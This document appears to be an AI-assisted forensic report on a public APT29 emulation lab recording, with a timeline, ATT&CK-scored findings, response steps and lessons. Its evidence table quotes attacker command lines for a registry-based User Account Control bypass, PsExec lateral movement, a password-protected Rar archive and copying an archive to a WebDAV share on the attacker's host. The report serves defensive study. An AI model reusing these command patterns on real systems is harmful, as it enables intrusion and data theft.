# C2: APT29 emulation, day 1

**Known-answer exercise on a public lab recording, not a real incident.** Prepared with an AI assistant, which wrote the queries and this report.

**Result: found 10 of 14** registered items. The questions and items were fixed in [PREREG.md](../PREREG.md) before any query was run. The queries were written after the files had been read offline, as the changelog there says.

All times are UTC, from `TimeCreated`. `98a0:372`-style references are the start of the file's `FileId` and the event's `EventIndex`. Passwords, hashes and long encoded text are removed, and addresses are written so they cannot be clicked.

## Summary

A user opened a program with a disguised name. The attacker searched for documents by file type, but only shortcuts were packed, then got around User Account Control, set two kinds of persistence and moved to a second computer with the user's password. After a restart both kinds of persistence ran.

## What happened

A user on SCRANTON opened a file that looked like a document. A right-to-left character in its name hid the .scr ending (`98a0:372`). It connected to 192.168.0[.]5 on port 1234, then started cmd.exe and PowerShell.

PowerShell searched for documents by file type (`98a0:1558`). Only three .lnk files and one .url file were packed into Draft.Zip (`98a0:1933`). The attacker then wrote a command into the registry and started sdclt.exe, and the command ran with high integrity (`98a0:6929`). The key was removed afterwards.

With these rights the attacker installed the service javamtsup and a shortcut in the Startup folder, ran a program that wrote a file called passwordsDB, exported data to a WebDAV share, and used PsExec with a password to start a program on NASHUA (`98a0:102445`). On NASHUA files were packed with Rar and a password, and the tools and archives were deleted. SCRANTON was restarted, and the service (`98a0:132297`) and the Startup item (`98a0:183717`) both ran.

## Timeline

### 2020-05-02

| Time (UTC) | Computer | What the event shows | Event |
|---|---|---|---|
| 02:55:57 | SCRANTON | The user opens the disguised program | `98a0:372` (record 346422) |
| 02:56:05 | SCRANTON | It starts cmd.exe | `98a0:649` (record 346562) |
| 02:56:15 | SCRANTON | cmd.exe starts PowerShell | `98a0:827` (record 346599) |
| 02:56:18 | SCRANTON | A script searches for documents by file type | `98a0:1558` (record 8328) |
| 02:56:20 | SCRANTON | Draft.Zip is written, holding four shortcut files | `98a0:2461` (record 347743) |
| 02:58:20 | SCRANTON | A command is written under Classes\Folder in the registry | `98a0:5628` (record 348643) |
| 02:58:43 | SCRANTON | sdclt.exe is started | `98a0:6066` (record 348722) |
| 02:58:46 | SCRANTON | The command runs with high integrity, past User Account Control | `98a0:6929` (record 349211) |
| 02:59:16 | SCRANTON | The registry key is removed | `98a0:9160` (record 350757) |
| 03:02:06 | SCRANTON | SDelete is run on the disguised program | `98a0:45304` (record 361496) |
| 03:03:16 | SCRANTON | SDelete deletes Draft.Zip, under a name made of Z | `98a0:49020` (record 362852) |
| 03:04:16 | SCRANTON | Service javamtsup is created | `98a0:50936` (record 549) |
| 03:04:24 | SCRANTON | hostui.lnk is placed in the Startup folder | `98a0:51064` (record 363197) |
| 03:04:36 | SCRANTON | A program called accesschk.exe runs | `98a0:52208` (record 364220) |
| 03:04:37 | SCRANTON | It writes a file called passwordsDB | `98a0:52223` (record 364235) |
| 03:06:01 | SCRANTON | PowerShell writes a .bmp file, the screenshot | `98a0:58875` (record 367516) |
| 03:08:52 | SCRANTON | OfficeSupplies.7z is copied to the WebDAV share on 192.168.0[.]4 | `98a0:89620` (record 12603) |
| 03:09:25 | NASHUA | PowerShell remoting session on NASHUA | `98a0:90530` (record 346370) |
| 03:14:43 | SCRANTON | PsExec64.exe is run against NASHUA, the last of several attempts | `98a0:102042` (record 387481) |
| 03:15:04 | NASHUA | PsExec's service starts python.exe on NASHUA | `98a0:102445` (record 351342) |
| 03:16:19 | NASHUA | Rar makes an archive with a password on NASHUA | `98a0:105506` (record 353030) |
| 03:16:53 | NASHUA | Rar.exe is deleted on NASHUA | `98a0:114776` (record 353550) |
| 03:17:43 | NASHUA | The archive on the desktop of NASHUA is deleted | `98a0:117721` (record 354559) |
| 03:18:32 | SCRANTON | Restart of SCRANTON is requested | `98a0:119588` (record 552) |
| 03:19:53 | SCRANTON | javamtsup.exe is started by the service manager | `98a0:132297` (record 395652) |
| 03:22:04 | SCRANTON | The Startup item runs after the user signs in | `98a0:183717` (record 437281) |

## Scored items

| Item | What the evidence must show | ATT&CK | Result | Evidence, or why not |
|---|---|---|---|---|
| A1 | A payload whose name is disguised with a right-to-left character is run from the desktop | T1204.002, T1036.002 | **Not found** | Partly shown, so not found. The disguised program was opened from Explorer, but from C:\ProgramData\victim and not from the desktop. The registered wording says desktop, and it is scored as written. See the query `A1-near`. |
| A2 | The payload starts cmd.exe and PowerShell | T1059.003, T1059.001 | **Found** | The program starts cmd.exe, and that cmd.exe starts PowerShell. `98a0:649` (record 346562). `98a0:827` (record 346599). |
| A3 | PowerShell collects documents by extension into Draft.Zip | T1119, T1560.001 | **Not found** | Partly shown, so not found. The script searches by extension and Draft.Zip is written, but the log lists what went in: three .lnk files and one .url file, and no document. The registered wording says documents, and it is scored as written. See the query `A3-near`. |
| A4 | sdclt.exe used to bypass User Account Control through a key under HKCU\Software\Classes\Folder | T1548.002 | **Found** | The key holds the command, sdclt.exe starts, first with medium and then with high integrity, and the command from the key runs with high integrity. `98a0:5628` (record 348643). `98a0:6066` (record 348722). `98a0:6639` (record 348988). `98a0:6746` (record 349079). `98a0:6929` (record 349211). |
| A5 | That registry key removed again | T1112 | **Found** | A Remove-Item command, and Sysmon records the deletion of the key. `98a0:9013` (record 8471). `98a0:9160` (record 350757). |
| A6 | sdelete64.exe deletes the payload and archives | T1070.004 | **Not found** | Partly shown, so not found. Deletions of the archives are recorded, but for the disguised program there is only the SDelete command, without a delete event. See the query `A6-near`. |
| A7 | Service javamtsup created | T1543.003 | **Found** | The Security and System logs record the new service and its path. `98a0:50932` (record 73622). `98a0:50936` (record 549). |
| A8 | hostui.lnk placed in the Startup folder | T1547.001 | **Found** | PowerShell writes the shortcut. `98a0:51064` (record 363197). |
| A9 | A browser password collector run under the name accesschk.exe | T1555.003, T1036.005 | **Not found** | Partly shown, so not found. The program has the name of Microsoft's AccessChk but no version details and no signature, and it writes a file called passwordsDB. No event ties it to a browser. See the query `A9-near`. |
| A10 | Data copied to a WebDAV share on the attacker's server | T1048 | **Found** | The share is mounted, the archive is copied to it, PowerShell connects to that server, and the WebDAV client of Windows stores a .7z file for sending. The server side is not recorded. `98a0:89616` (record 12601). `98a0:89620` (record 12603). `98a0:89586` (record 384417). `98a0:89942` (record 384662). |
| A11 | PsExec64.exe starts a program on the second computer | T1021.002, T1569.002 | **Found** | The command on SCRANTON, and python.exe started by PSEXESVC.exe on NASHUA. `98a0:102042` (record 387481). `98a0:102445` (record 351342). |
| A12 | Rar.exe makes a password-protected archive on the second computer | T1560.001 | **Found** | The option -hp sets a password and also hides the file names. Rar.exe then writes the archive. `98a0:105506` (record 353030). `98a0:105751` (record 353215). |
| A13 | Tools and archives deleted on the second computer | T1070.004 | **Found** | Delete events for Rar.exe, for the archive on the desktop and for SDelete itself. `98a0:114776` (record 353550). `98a0:117721` (record 354559). `98a0:118498` (record 355222). |
| A14 | Service javamtsup runs after the restart | T1543.003 | **Found** | After the system start, services.exe starts the program as SYSTEM. `98a0:132297` (record 395652). |

## Evidence

Queries are in [`queries/cases/C2`](../queries/cases/C2), their saved output in [`evidence/cases/C2.json`](../evidence/cases/C2.json). They ran on 2026-12-24 16:15 UTC. The key events, as the queries returned them:

| Event | Shows |
|---|---|
| `98a0:649` | `C:\ProgramData\victim\â€®cod.3aka3.scr started: "C:\windows\system32\cmd.exe"` |
| `98a0:827` | `C:\Windows\System32\cmd.exe started: powershell` |
| `98a0:5628` | `HKU\S-1-5-21-1830255721-3727074217-2423397540-1107_Classes\Folder\shell\open\command\(Default) = powershell.exe -noni -noexit -ep bypass -window hidden -c "sal a New-Object;Add-Type -AssemblyName 'System.Drawing'; $g=` |
| `98a0:6066` | `C:\Windows\System32\cmd.exe started with Medium integrity: "C:\windows\system32\sdclt.exe"` |
| `98a0:6639` | `C:\Windows\System32\cmd.exe started with High integrity: "C:\windows\system32\sdclt.exe"` |
| `98a0:6746` | `C:\Windows\System32\sdclt.exe started with High integrity: "C:\Windows\System32\control.exe" /name Microsoft.BackupAndRestoreCenter` |
| `98a0:6929` | `C:\Windows\System32\control.exe started with High integrity: "PowerShell.exe" -noni -noexit -ep bypass -window hidden -c "sal a New-Object;Add-Type -AssemblyName 'System.Drawing'; $` |
| `98a0:9013` | `Remove-Item -Path HKCU:\Software\Classes\Folder* -Recurse -Force` |
| `98a0:9160` | `DeleteKey HKU\S-1-5-21-1830255721-3727074217-2423397540-1107_Classes\Folder\shell\open\command` |
| `98a0:50932` | `service javamtsup -> C:\Windows\System32\javamtsup.exe` |
| `98a0:50936` | `service Java(TM) Virtual Machine Support Service -> C:\Windows\System32\javamtsup.exe` |
| `98a0:51064` | `C:\windows\system32\WindowsPowerShell\v1.0\powershell.exe wrote C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp\hostui.lnk` |
| `98a0:89616` | `New-PSDrive -> \\192.168.0[.]4\webdav` |
| `98a0:89620` | `Copy-Item C:\Users\pbeesly\AppData\Roaming\OfficeSupplies.7z -> WebDavShare:\OfficeSupplies.7z` |
| `98a0:89586` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe -> 192.168.0[.]4:80` |
| `98a0:89942` | `C:\windows\system32\svchost.exe wrote C:\Windows\ServiceProfiles\LocalService\AppData\Local\Temp\TfsStore\Tfs_DAV\{D41027F8-ED53-41EF-8E3F-1F4E4D876B5A}.7z` |
| `98a0:102042` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe started: "C:\Program Files\SysinternalsSuite\PsExec64.exe" -accepteula \\NASHUA -u dmevals\pbeesly -p <password removed> -i 2 C:\Windows\Temp\python.exe` |
| `98a0:102445` | `C:\Windows\PSEXESVC.exe started: "C:\Windows\Temp\python.exe"` |
| `98a0:105506` | `"C:\Windows\Temp\Rar.exe" a -hp<password removed> C:\Users\pbeesly\Desktop\working.zip C:\Users\pbeesly\AppData\Roaming\working.zip` |
| `98a0:105751` | `C:\Windows\Temp\Rar.exe wrote C:\Users\pbeesly\Desktop\working.zip` |
| `98a0:114776` | `C:\Windows\Temp\sdelete64.exe deleted C:\Windows\Temp\Rar.exe` |
| `98a0:117721` | `C:\Windows\Temp\sdelete64.exe deleted C:\Users\pbeesly\Desktop\working.zip` |
| `98a0:118498` | `C:\windows\system32\cmd.exe deleted C:\Windows\Temp\sdelete64.exe` |
| `98a0:132297` | `C:\Windows\System32\services.exe started as NT AUTHORITY\SYSTEM: C:\Windows\System32\javamtsup.exe` |

## Answers to the registered questions

1. **Which file did the user open, and what did it start?** A .scr program in C:\ProgramData\victim whose name hides its type (`98a0:372`). It started cmd.exe (`98a0:649`), which started PowerShell (`98a0:827`).
2. **How did the attacker get past User Account Control?** By writing a command under Classes\Folder in the user's part of the registry and starting sdclt.exe, which is trusted to run with high integrity and used that command (`98a0:6929`).
3. **Which persistence was set, and did it run later?** The service javamtsup (`98a0:50936`) and hostui.lnk in the Startup folder (`98a0:51064`). Both ran after the restart (`98a0:132297`; `98a0:183717`).
4. **How was the second computer reached?** With PsExec and the password of the user (`98a0:102042`). A PowerShell remoting session on NASHUA came before it (`98a0:90530`).
5. **What was collected, and what was deleted afterwards?** Collected: four shortcut files on each computer (`98a0:1933`; `98a0:104852`), the Downloads folder of SCRANTON with a certificate file and a screenshot (`98a0:86739`), and the clipboard (`98a0:61162`). A keylogger was started (`98a0:61576`). Deleted on NASHUA: the Rar program (`98a0:114776`), both archives (`98a0:116776`; `98a0:117721`) and SDelete itself (`98a0:118498`). Deleted on SCRANTON: Draft.Zip and SysinternalsSuite.zip by SDelete (query `A6-near`) and OfficeSupplies.7z by PowerShell (`98a0:89960`). SDelete was also run on the disguised program.

## Impact

In the lab, two computers and one domain account were under the attacker's control, SCRANTON with SYSTEM rights. An archive was copied to the attacker's WebDAV server, and a second one was made on NASHUA. The logs list four shortcut files for Draft.Zip and for the archive on NASHUA. OfficeSupplies.7z was made from the whole Downloads folder; the saved events show a certificate file and a screenshot written there before.

## Response steps

What a responder would do if this were a live case:

1. Isolate SCRANTON and NASHUA.
2. Reset the user's password at once, since it was used on a command line, and check every computer where the account signed in.
3. Remove the service javamtsup, the Startup shortcut and the hostui files, or better, rebuild both computers.
4. Block 192.168.0[.]4 and 192.168.0[.]5 and search all computers for connections to them.
5. Revoke certificates that could be exported from SCRANTON: a .pfx file was in the folder that was packed and copied out.
6. Use the logged file lists and the content of the Downloads folder to work out what left the network, and tell the owners.

## Lessons

- A key under Classes\Folder\shell\open\command in a user's own registry has almost no normal use and is a good alert.
- The service was visible in the System log when it was made, before the restart that started it.
- SDelete renames a file before deleting it. The delete event can then have a name made of Z, so a search for the old name can miss it.
- The disguised name was saved wrongly in this recording. A search for the exact character finds nothing, so search for the readable part, cod.3aka3.scr.

## Also seen, not scored

- A screenshot command ran and a .bmp file was written (`98a0:57899`; `98a0:58875`), the clipboard was read (`98a0:61162`) and a keylogger was started (`98a0:61576`), all with PowerShell (T1113, T1115, T1056.001).
- PowerShell wrote a .pfx file, a type that can hold a certificate with its key, to the Downloads folder (`98a0:53006`) and deleted it after the copy (`98a0:89957`) (T1552.004).
- python.exe, the program started on NASHUA, was first copied there from the WebDAV share (`98a0:92265`; `98a0:92490`) (T1570).
- The Startup item ran a chain that ended in hostui.exe (`98a0:185072`) (T1547.001). The plan has this step, but it was not registered as an item.
- There is 1 BITS client event. By the registered rule it is listed and not scored; its content was not used (query `bits`).

## Data

| FileId | File | Events | First | Last | Odd dates | BITS client events |
|---|---|---|---|---|---|---|
| `98a073140860560d` | apt29_evals_day1_manual.zip | 196,081 | 2020-05-02T02:55:26 | 2020-05-02T03:28:20 | 0 | 1 |

Odd dates are events more than 30 days from the middle of their file. By the registered rule they would be left out of the timeline and evidence.

## Documentation used

- dataset: https://github.com/OTRF/Security-Datasets/tree/d9d40ef123d2c87d5d3df28c96bcab4f0faccc87/datasets/compound/apt29
- plan: https://github.com/mitre-attack/attack-arsenal/tree/201db70f403676cc8ec090035f17d98cf9995244/adversary_emulation/APT29/Emulation_Plan/Day%201

Known limits from the plan: The plan was written for MITRE's own lab, so names and paths may differ here. The dataset page does not say that every step was run. The recording holds one BITS client event; the BITS rule below applies.

This page is generated by `scripts/cases.py report`.
